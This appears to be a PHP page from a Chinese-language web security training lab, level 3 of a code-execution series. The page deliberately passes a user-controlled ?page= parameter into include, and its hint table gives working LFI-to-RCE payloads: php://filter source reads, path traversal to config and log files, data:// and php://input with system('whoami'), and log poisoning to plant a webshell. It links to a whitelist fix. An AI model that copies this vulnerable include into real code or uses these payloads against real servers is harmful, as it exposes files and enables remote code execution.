<?php
/**
 * 代码执行 · Level 3：include 文件包含（LFI → RCE）
 * 场景：多页面模板切换，页码参数直接拼进 include 路径
 */

declare(strict_types=1);

require __DIR__ . '/../config.php';

$requested = (string) ($_GET['page'] ?? '');
$page      = $requested !== '' ? $requested : 'pages/about.php';
$output    = '';
$error     = '';

ob_start();
try {
    // ================== 漏洞点 ==================
    // 包含路径完全由用户决定，可跨目录读取任意文件（../../config.php）；
    // PHP 伪协议（php://filter、php://input、data://）能让「读文件」升级成「执行代码」。
    // ============================================
    $ok = @include $page;
    $output = (string) ob_get_clean();

    if ($ok === false && $requested !== '') {
        $error = 'include 失败：' . $page . ' 不存在或无法被包含';
    }
} catch (Throwable $e) {
    ob_end_clean();
    $error = get_class($e) . ': ' . $e->getMessage();
}

if ($requested !== '') {
    lab_log('RCE-LFI', $page, $output !== '' ? $output : $error);
}

lab_header('代码执行 · Level 3：include 文件包含', '场景：模板切换器，?page= 参数直接决定 include 的文件');
?>

<section class="card">
  <h2>漏洞代码</h2>
<pre class="code">$page = $_GET['page'];
include $page;   // ← 包含路径完全可控</pre>
  <p class="meta">include / include_once / require / require_once 都是同类问题；
    配合 <code>php://filter</code> 可读源码，配合日志 / 上传文件可执行代码。</p>
</section>

<section class="card">
  <h2>功能入口</h2>
  <div class="row" style="margin-bottom:14px">
    <a class="item" style="flex:1" href="?page=pages/about.php"><h3>关于本站</h3><p>pages/about.php</p></a>
    <a class="item" style="flex:1" href="?page=pages/help.php"><h3>使用帮助</h3><p>pages/help.php</p></a>
  </div>
  <form method="get" class="form">
    <label for="page">或直接指定页面路径</label>
    <div class="row">
      <input id="page" type="text" name="page" value="<?= h($requested) ?>" placeholder="pages/help.php" autocomplete="off">
      <button type="submit">加载</button>
    </div>
  </form>
  <p class="meta">当前工作目录：<code><?= h(getcwd() ?: '') ?></code> · 实际包含：<code><?= h($page) ?></code></p>
</section>

<section class="card">
  <h2>包含结果</h2>
  <?php if ($error !== ''): ?>
  <p class="err"><?= h($error) ?></p>
  <?php endif; ?>
  <pre class="out"><?= h($output === '' ? '（无输出）' : $output) ?></pre>
</section>

<?php
lab_hint(<<<'HTML'
<table class="tbl">
  <tr><th style="width:150px">目的</th><th>payload</th><th>说明</th></tr>
  <tr><td>读源码</td><td><code>php://filter/convert.base64-encode/resource=../config.php</code></td>
      <td>以 base64 输出，绕过 PHP 解析，拿到源码后自行解码</td></tr>
  <tr><td>绝对路径读文件</td><td><code>../../logs/attack.log</code> / <code>C:/Windows/win.ini</code></td>
      <td>相对路径基于当前工作目录（见上方提示）</td></tr>
  <tr><td>执行任意代码</td><td><code>data://text/plain,&lt;?php system('whoami');?&gt;</code></td>
      <td>需要 <code>allow_url_include=On</code></td></tr>
  <tr><td>执行 POST 内容</td><td><code>php://input</code></td>
      <td>POST body 里写 <code>&lt;?php system('whoami');?&gt;</code>，需要 <code>allow_url_include=On</code></td></tr>
  <tr><td>包含日志 getshell</td><td>先把 <code>&lt;?php ... ?&gt;</code> 写进 <code>logs/attack.log</code>，再包含它</td>
      <td>日志内容含 <code>&lt;?php</code> 就会被解析，是真实渗透里的经典链</td></tr>
</table>
<p>补充：L1（eval）与 L3（包含）能串联 —— 先用第 3 关的命令执行把一句话木马写进站点目录，再用本关包含它。</p>
HTML);
?>

<section class="card">
  <h2>思考</h2>
  <p class="sub" style="margin-bottom:0">
    「文件包含」本身不是漏洞，路径可控才是。修复方式是把入参映射成白名单键值，见
    <a href="/fix/code-include.php">修复对照 · 文件包含</a>。
  </p>
</section>

<?php lab_footer(); ?>
